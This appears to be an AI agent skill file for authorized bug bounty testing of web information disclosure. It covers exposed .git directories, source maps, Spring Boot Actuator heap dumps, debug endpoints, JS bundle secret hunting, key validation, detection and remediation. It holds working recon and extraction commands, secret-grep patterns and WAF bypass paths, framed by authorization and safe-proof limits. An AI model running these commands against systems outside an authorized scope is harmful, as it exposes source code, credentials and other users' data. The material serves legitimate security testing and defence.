---
name: godmode-info-disclosure
description: "Information disclosure for authorized web and bug bounty testing: exposed .git directories and backup files (git-dumper), JavaScript source maps (sourcemapper), Spring Boot Actuator heapdump/env and other debug endpoints (Laravel Ignition, Symfony profiler, Werkzeug, phpinfo, server-status), verbose stack traces, JavaScript bundle analysis for hidden endpoints and keys (jsluice, LinkFinder), secrets scanning (TruffleHog, Nuclei exposure templates), CDN and proxy debug headers, and validating a found key safely with read-only identity calls before reporting. Load when hunting leaked source, credentials, tokens, internal hostnames or debug features on a web target. Do not use for OSINT on people or code hosts (use godmode-osint) or for CI/CD secret extraction from pipelines (use godmode-cicd-secrets)."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / static assets / debug endpoints"
severity: high
difficulty: beginner
triggers:
  - "information disclosure"
  - "exposed .git"
  - "source map leak"
  - "actuator heapdump"
  - "secrets in javascript"
  - "leaked api key"
  - "debug endpoint exposed"
  - "verbose error stack trace"
  - "js bundle analysis"
  - "backup file exposure"
tags:
  - info-disclosure
  - secrets
  - recon
  - web
  - bug-bounty
mitre:
  - T1190
  - T1552
  - T1594
cwe:
  - CWE-200
  - CWE-527
  - CWE-538
  - CWE-540
  - CWE-209
  - CWE-215
  - CWE-798
owasp:
  - "A05:2021"
  - "A02:2025"
  - "WSTG-INFO-05"
  - "WSTG-CONF-04"
  - "WSTG-ERRH-01"
capec:
  - CAPEC-118
tools:
  - git-dumper
  - sourcemapper
  - jsluice
  - linkfinder
  - trufflehog
  - nuclei
  - ffuf
  - jdumpspider
  - burp-suite
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-asset-discovery
  - godmode-fast-checking
  - godmode-cicd-secrets
  - godmode-aws
  - godmode-path-traversal
  - godmode-edge-misconfiguration
  - godmode-nextjs-rsc
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Information disclosure vulnerabilities"
    url: "https://portswigger.net/web-security/information-disclosure"
    kind: docs
  - title: "PortSwigger Research — Pwned as intended: weaponizing documentation at scale (Zakhar Fedotkin)"
    url: "https://portswigger.net/research/pwned-as-intended"
    date: "2026-12-12"
    kind: research
  - title: "d0ge/bart — research tool and header wordlist released with 'Pwned as intended'"
    url: "https://github.com/d0ge/bart"
    date: "2026-12"
    kind: tool
  - title: "Intruder — Secrets detection in JavaScript bundles (Benjamin Marr)"
    url: "https://www.intruder.io/research/secrets-detection-javascript"
    date: "2025-12-11"
    kind: research
  - title: "CVE-2025-48927 — TeleMessage exposed Spring Boot Actuator /heapdump (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-48927"
    date: "2025-05-28"
    kind: cve
  - title: "GreyNoise Labs — Checking the scope of CVE-2025-48927"
    url: "https://www.labs.greynoise.io/grimoire/2025-07-16-checking-the-scope-of-cve-2025-48927/"
    date: "2025-07-16"
    kind: research
  - title: "Spring Boot reference — Actuator endpoints (exposure, heapdump, show-values)"
    url: "https://docs.spring.io/spring-boot/reference/actuator/endpoints.html"
    kind: docs
  - title: "CVE-2021-3129 — Laravel Ignition debug-mode RCE (CVE record)"
    url: "https://www.cve.org/CVERecord?id=CVE-2021-3129"
    date: "2021-01-12"
    kind: cve
  - title: "git-dumper (arthaud) — README"
    url: "https://github.com/arthaud/git-dumper"
    kind: tool
  - title: "sourcemapper (denandz) — README"
    url: "https://github.com/denandz/sourcemapper"
    kind: tool
  - title: "jsluice (Bishop Fox) — CLI source and usage"
    url: "https://github.com/BishopFox/jsluice"
    kind: tool
  - title: "LinkFinder (GerbenJavado) — README"
    url: "https://github.com/GerbenJavado/LinkFinder"
    kind: tool
  - title: "TruffleHog (Truffle Security) — README"
    url: "https://github.com/trufflesecurity/trufflehog"
    kind: tool
  - title: "JDumpSpider (whwlsfb) — heap dump secret extractor"
    url: "https://github.com/whwlsfb/JDumpSpider"
    kind: tool
  - title: "Nuclei templates — springboot-heapdump.yaml"
    url: "https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/springboot/springboot-heapdump.yaml"
    kind: tool
  - title: "KeyHacks (streaak) — validating leaked API keys"
    url: "https://github.com/streaak/keyhacks"
    kind: tool
  - title: "AWS STS API Reference — GetCallerIdentity (no permissions required)"
    url: "https://docs.aws.amazon.com/STS/latest/APIReference/API_GetCallerIdentity.html"
    kind: docs
  - title: "OWASP WSTG v4.2 — Information Gathering, Configuration, and Error Handling tests"
    url: "https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/"
    kind: standard
---

# Information Disclosure — Leaked Source, Secrets and Debug Features

Information disclosure is the cheapest high-severity class in bug bounty: one exposed `.git`, source map, heap dump or bundled token can hand over source code, database passwords or a cloud identity without any injection. The skill is breadth and triage: enumerate every place a web stack leaks by accident (VCS metadata, build artefacts, debug and management endpoints, error pages, client bundles, proxy debug headers), then prove impact with the least-invasive read that shows the secret is live.

> **Authorization:** Only run these techniques against systems within a written, authorized scope (signed engagement, bug-bounty program policy, your own lab, or a CTF). Confirm scope and rules of engagement before acting. See `godmode-rules-of-engagement`. A found credential is evidence, not access: validate it with one read-only identity call at most, never use it to browse data, and report it at once.

## Quick Workflow

1. **Collect URLs and JS.** Crawl (katana/Burp), pull historical URLs, list every `.js` and `.map`. See `godmode-asset-discovery`.
2. **Sweep cheap paths.** `.git/HEAD`, `.env`, backups, `.DS_Store`, actuator, profiler, `server-status`, `phpinfo`, API docs. Nuclei `exposure` and `misconfig` tags do this at scale.
3. **Analyse bundles.** jsluice/LinkFinder for endpoints and parameters; jsluice `secrets` and TruffleHog for keys; recover sources from maps.
4. **Trigger errors.** Malformed types, unexpected methods, huge values, unknown routes. Read stack traces, framework versions, file paths, SQL.
5. **Probe debug headers and documented features.** CDN/proxy debug headers, storage response overrides (see "Current Techniques").
6. **Triage.** Is it secret, is it live, what does it unlock? Validate keys with a read-only identity call only.
7. **Report** with the exact URL, the redacted secret, the identity call output and the blast radius. Rotate-and-remove is the fix.

---

## Reconnaissance & Surface Mapping

```bash
# 1. URL and JS inventory (in-scope hosts only)
katana -u https://target.example -jc -d 3 -silent | tee urls.txt
grep -Ei '\.js(\?|$)' urls.txt | sort -u > js.txt
grep -Ei '\.map(\?|$)' urls.txt | sort -u > maps.txt

# 2. Nuclei exposure and misconfiguration sweep (rate-limit to the program's rules)
nuclei -l hosts.txt -tags exposure,config,misconfig -rl 20 -o nuclei-exposure.txt

# 3. Content discovery for backups, VCS and debug paths (wordlist in arsenal.md)
ffuf -u https://target.example/FUZZ -w disclosure-paths.txt -mc 200,206,401,403 -ac -t 20
```

Where leaks hide, by layer:

| Layer | Typical leak | First probe |
|---|---|---|
| VCS / build | `.git/`, `.svn/`, `.hg/`, `.DS_Store`, `*.map` | `GET /.git/HEAD` returns `ref: refs/heads/...` |
| Config | `.env`, `config.php.bak`, `web.config~`, `appsettings.Development.json` | backup suffix ladder (arsenal §2) |
| Framework debug | Actuator, Ignition, Symfony `/_profiler`, Werkzeug console, Django `DEBUG=True` 404 page | arsenal §3 |
| Server | `/server-status`, `/server-info`, `phpinfo()`, directory listings | arsenal §3 |
| API docs | `/swagger.json`, `/v3/api-docs`, `/openapi.json`, GraphQL introspection | see `godmode-graphql`, `godmode-api-security` |
| Client | JS bundles, inlined `process.env`, `__NEXT_DATA__`, source maps | jsluice / sourcemapper |
| Edge | CDN/proxy debug headers, storage `response-*` overrides | "Current Techniques" |

---

## Detection & Triage

Low-noise confirmations before any bulk download:

```bash
# Exposed git: HEAD and config are small and decisive
curl -s https://target.example/.git/HEAD            # "ref: refs/heads/main" = exposed
curl -s https://target.example/.git/config          # remote URL, sometimes with embedded credentials

# Source map referenced from a bundle?
curl -s https://target.example/static/js/main.abc123.js | tail -c 300 | grep -o 'sourceMappingURL=.*'
curl -sI https://target.example/static/js/main.abc123.js.map | head -1

# Actuator: index first, never pull heapdump until scope allows it
curl -s https://target.example/actuator | jq '._links | keys'
curl -sI https://target.example/actuator/heapdump | grep -i -E 'content-(type|length)'

# Error verbosity: type confusion and unknown route
curl -s 'https://target.example/api/items/abc'      # expects int
curl -s -X PATCH https://target.example/login       # unexpected method
```

Decision tree:

- `.git/HEAD` returns a ref and `.git/index` is 200: full source is likely recoverable. Go to git-dumper.
- `.git/HEAD` returns 403 but `.git/config` or `.git/logs/HEAD` returns 200: per-file fetch still works (deny rules often match only the directory).
- `*.map` returns JSON with `"sources"` and `"sourcesContent"`: original source recoverable offline.
- `/actuator` lists `heapdump`, `env`, `configprops`, `mappings`: treat heapdump as critical (memory holds live secrets). `env` values masked as `******` mean `show-values` is `never` (the Spring Boot default); still report the exposure.
- Stack trace names a framework and version: map to known CVEs, then stop at proof.
- A key-looking string in JS: classify (publishable vs secret, see Triage table in arsenal §6) before validating.

---

## Exploitation

### Exposed version control

```bash
# git-dumper: URL then output dir. Run in a container or throwaway VM.
git-dumper https://target.example/.git ./loot-git
git-dumper --any-status https://target.example/.git ./loot-git   # server returns content with 500/403
cd loot-git && git log --oneline | head && git show --stat HEAD
# secrets anywhere in history, verified results only
trufflehog git file://$(pwd) --results=verified,unknown --json > ../th-git.json
```

The git-dumper README warns that every byte of a dumped repo is attacker-controlled; recent versions disable dumped hooks and `config`, but run it isolated anyway. `.svn` (wc.db SQLite), `.hg` and `.bzr` leak the same way; see arsenal §1.

### Source maps

```bash
sourcemapper -url https://target.example/static/js/main.abc123.js.map -output ./src-map
sourcemapper -jsurl https://target.example/static/js/main.abc123.js -output ./src-map  # follows sourceMappingURL, incl. data: URLs
sourcemapper -dir ./maps -output ./src-map                                             # batch of saved .map files
```

Recovered sources expose internal API routes, feature flags, admin-only components, hard-coded keys and comments. Search them with the same secret scanners.

### JavaScript bundle analysis

```bash
# endpoints and parameters
jsluice urls -R https://target.example/ main.js chunk-*.js | jq -r '.url' | sort -u
python3 linkfinder.py -i https://target.example -d -o cli
# secrets with jsluice's built-in matchers, then TruffleHog over the saved bundles
jsluice secrets main.js chunk-*.js | jq -c '{kind,data}'
trufflehog filesystem ./bundles --results=verified,unknown
```

What to grep for after extraction: `process.env`, `NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`, `apiKey`, `secret`, `Authorization`, `Bearer `, `-----BEGIN`, internal hostnames (`.internal`, `.corp`, `10.`), feature flags (`isAdmin`, `debug`, `beta`), and unreferenced API paths. Intruder's 2025 study found most live tokens came from build scripts that inlined the whole `process.env` into the bundle, so a key that is not `NEXT_PUBLIC_`/`VITE_` prefixed in source can still ship to the browser.

### Spring Boot Actuator and heap dumps

```bash
curl -s https://target.example/actuator/env | jq '.propertySources[].properties | keys' | head
curl -s https://target.example/actuator/mappings | jq -r '..|.patterns? // empty | .[]' | sort -u   # hidden routes
# heapdump: only if the program allows downloading large artefacts; it contains other users' data
curl -s -o heap.hprof https://target.example/actuator/heapdump
java -jar JDumpSpider-<ver>-full.jar heap.hprof      # data sources, config properties, cloud keys
strings -n 8 heap.hprof | grep -E 'password=|AKIA[0-9A-Z]{16}|jdbc:' | head
```

Also try the root-mapped variant `/heapdump` (Spring Boot 1.x and custom base paths; the TeleMessage case) and prefixes like `/manage`, `/admin/actuator`, `/api/actuator`. Spring Boot exposes only `health` over HTTP by default, so any other endpoint reachable from the internet is a deliberate or mistaken `management.endpoints.web.exposure.include` change.

### Other debug features

| Feature | Probe | Why it matters |
|---|---|---|
| Laravel Ignition | `GET /_ignition/health-check`; error page shows `APP_DEBUG` | Ignition < 2.5.2 with debug mode: RCE, CVE-2021-3129 |
| Symfony profiler | `/_profiler`, `/_profiler/phpinfo`, `/app_dev.php` | request history including other users' headers and env |
| Werkzeug debugger | trigger an exception; `/console` | interactive console (PIN-protected; PIN is derivable with file read, see `godmode-path-traversal`) |
| Django `DEBUG=True` | request an unknown path | full URLconf, settings names, SQL in error pages |
| ASP.NET | `/trace.axd`, `/elmah.axd`, yellow screen of death | request traces with cookies |
| Apache / PHP | `/server-status`, `/server-info`, `phpinfo.php`, `info.php` | internal IPs, client URLs with tokens, env vars |

### Verbose errors

Force the application down its error path: wrong types (`id=abc`, `id[]=1`, `{"id":{}}`), oversize values, invalid JSON, unknown enum values, `Accept: application/xml`, unsupported methods, `%00`, unbalanced quotes. Record stack frames, absolute paths (they feed `godmode-path-traversal`), library versions, SQL fragments (feed `godmode-sqli`) and internal hostnames (feed `godmode-ssrf`).

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2026-12-12 | Documented features as bugs: CDN/proxy debug headers and storage response overrides | Akamai, Envoy, S3, Wasabi, Varnish | Fedotkin, "Pwned as intended": `Pragma: akamai-x-get-extracted-values` leaked edge variables including a token that opened a dev environment; S3 `response-content-type` override turned a JS file into HTML for XSS; Envoy `X-Envoy-*` headers honoured from outside. Header wordlist in `d0ge/bart`. |
| 2025-12-11 | Secrets in JS bundles missed by base-page scanners | Any SPA | Intruder scanned about 5 million apps, found over 42,000 tokens across 334 types, including 688 code-repository tokens; key cause was build scripts inlining all of `process.env`. Scan every bundle, not the landing page. |
| 2025-05 | CVE-2025-48927 TeleMessage `/heapdump` | Spring Boot Actuator | Exploited in the wild; GreyNoise reports the dump (about 150 MB) held plaintext usernames and passwords. CISA added it to KEV on 2025-07-01. |
| 2021-01 | CVE-2021-3129 Laravel Ignition | Laravel debug mode | Still found on bounty targets; debug pages are the entry point. |

---

## WAF / Filter / Defense Bypass

See [bypasses.md](bypasses.md) for the full ladder. Short version: deny rules on `/.git/` often miss `/.git/config`, `/%2e git/`, case variants on case-insensitive servers, or alternate vhosts and origin IPs; actuator blocks often miss alternate base paths, trailing slashes, `;` path parameters on Tomcat/Spring (`/actuator;/env`) and `..;/` prefixes; source maps removed from the CDN may still be served from the origin or an older build hash.

---

## Proving Impact (Safe PoC)

- **Source / VCS:** show `git log -1` metadata and one non-sensitive file path; do not publish source.
- **Secrets:** redact all but the prefix and last 4 characters. Validate with one read-only identity call (arsenal §6), for example `aws sts get-caller-identity` (needs no IAM permission and changes nothing) or `GET https://api.github.com/user` for a GitHub token. Stop there: no listing buckets, no reading repos, no sending messages.
- **Heap dump / actuator:** show the endpoint returns `application/octet-stream` with HPROF header `JAVA PROFILE 1.0.x` (HotSpot; OpenJ9 returns PHD format) and name the classes of secret found; do not attach the dump to the report.
- **Debug pages:** a screenshot of the debug banner or version string is enough; do not run commands in a debugger console unless the program explicitly allows RCE proof, then use `id` only.
- Delete downloaded artefacts after the report is accepted, and say so in the report.

---

## Detection / Defender View

- Web logs: requests for `/.git/`, `/.env`, `*.map`, `*.bak`, `/actuator/*`, `/_profiler`, `/server-status` from external IPs, especially bursts of many distinct sensitive paths from one client (scanner signature). Large `200` responses on `/actuator/heapdump` are an incident.
- WAF/CDN: alert on `Pragma: akamai-*` debug values, `X-Envoy-*` request headers and `response-*` query parameters on storage-backed paths arriving from the internet.
- Secret scanning: run TruffleHog or equivalent in CI on built artefacts (the `dist/` bundle), not only on source, so inlined env values are caught before deploy.
- Cloud: CloudTrail `GetCallerIdentity` from an unfamiliar IP with a long-lived key is a classic sign a leaked key is being tested; treat it as compromise.
- GreyNoise and similar sensors show mass scanning for actuator endpoints; external attack-surface tools should alert on new exposures.

---

## Remediation

- **Deploy artefacts, not repositories.** Exclude `.git`, `.env`, backups and editor files from images; add server deny rules for dot-files as defence in depth.

```nginx
location ~ /\.(?!well-known) { deny all; return 404; }
location ~* \.(bak|old|orig|swp|map)$ { deny all; return 404; }
```

- **Source maps:** do not publish them (`productionSourceMap: false`, `devtool: false` or `hidden-source-map` uploaded only to the error tracker).
- **Client bundles:** only expose prefixed public variables; never pass the whole `process.env` to a bundler `define`. Scan `dist/` in CI.
- **Spring Boot Actuator:**

```properties
management.endpoints.web.exposure.include=health,info
management.endpoint.heapdump.access=none
management.endpoint.env.show-values=never
management.server.port=8081   # separate, non-public management port
```

- **Debug modes off in production** (`APP_DEBUG=false`, `DEBUG=False`, no Werkzeug debugger, no Symfony dev front controller), generic error pages, and errors logged server-side with a correlation ID.
- **Edge:** strip internal debug headers (`Pragma` debug values, `X-Envoy-*`) at the edge, and restrict storage `response-*` overrides to signed URLs.
- **Leaked secrets:** rotate first, then remove from history; a secret that was public must be treated as compromised regardless of how short the exposure.

---

## Engagement Cheatsheet

```bash
katana -u https://t -jc -d 3 -silent > urls.txt; grep -Ei '\.js(\?|$)' urls.txt | sort -u > js.txt
nuclei -l hosts.txt -tags exposure,config,misconfig -rl 20
ffuf -u https://t/FUZZ -w disclosure-paths.txt -mc 200,206,401,403 -ac -t 20
curl -s https://t/.git/HEAD && git-dumper https://t/.git ./g && trufflehog git file://./g --results=verified,unknown
while read u; do curl -s "$u" -o "js/$(echo $u | md5sum | cut -c1-8).js"; done < js.txt
jsluice urls -R https://t/ js/*.js | jq -r .url | sort -u; jsluice secrets js/*.js
trufflehog filesystem ./js --results=verified,unknown
sourcemapper -jsurl https://t/static/js/main.js -output ./src
curl -s https://t/actuator | jq ._links
aws sts get-caller-identity   # with the found key in env vars, once, then stop and report
```

---

## Pitfalls & OPSEC

- **Publishable keys are not bugs.** Stripe `pk_live_`, Google Maps browser keys restricted by referrer, Firebase web config, Sentry DSNs and Algolia search-only keys are designed to be public. Report only if the key has privileges it should not (check restrictions, write scopes).
- **TruffleHog verification calls the provider's API** with the key. That is a read-only check for most detectors, but confirm the program allows any use of found credentials; some programs forbid it outright.
- **Never pivot** with a found credential (no `s3 ls`, no repo clone, no DB login). Impact is argued from the identity and the scopes, not demonstrated by using them.
- Heap dumps and debug histories contain other people's data. Minimise download, store encrypted, delete after triage.
- Soft-404 pages return 200 for every path; use `-ac` in ffuf and compare sizes before claiming exposure.
- `.git` on a static host may be an intentional public mirror of an open-source repo; check before reporting.
- Many programs list "verbose errors without sensitive data" and "software version disclosure" as out of scope or informative; chain them into a concrete bug before submitting.

---

## Key References

- MITRE ATT&CK: T1190, T1552, T1594 · CWE-200, CWE-527, CWE-538, CWE-540, CWE-209, CWE-215, CWE-798 · OWASP A05:2021, A02:2025, WSTG-INFO-05, WSTG-CONF-04, WSTG-ERRH-01 · CAPEC-118
- PortSwigger Academy, Information disclosure: https://portswigger.net/web-security/information-disclosure
- Fedotkin, "Pwned as intended" (2026-12-12): https://portswigger.net/research/pwned-as-intended and tool https://github.com/d0ge/bart
- Intruder, secrets in JS bundles (2025-12-11): https://www.intruder.io/research/secrets-detection-javascript
- CVE-2025-48927: https://www.cve.org/CVERecord?id=CVE-2025-48927 · GreyNoise analysis (2025-07-16): https://www.labs.greynoise.io/grimoire/2025-07-16-checking-the-scope-of-cve-2025-48927/
- CVE-2021-3129: https://www.cve.org/CVERecord?id=CVE-2021-3129
- Spring Boot Actuator endpoints: https://docs.spring.io/spring-boot/reference/actuator/endpoints.html
- AWS GetCallerIdentity: https://docs.aws.amazon.com/STS/latest/APIReference/API_GetCallerIdentity.html
- Tools: https://github.com/arthaud/git-dumper · https://github.com/denandz/sourcemapper · https://github.com/BishopFox/jsluice · https://github.com/GerbenJavado/LinkFinder · https://github.com/trufflesecurity/trufflehog · https://github.com/whwlsfb/JDumpSpider · https://github.com/streaak/keyhacks · https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/springboot/springboot-heapdump.yaml
- OWASP WSTG v4.2: https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/
- Payloads and path lists: [arsenal.md](arsenal.md) · bypass ladder: [bypasses.md](bypasses.md)
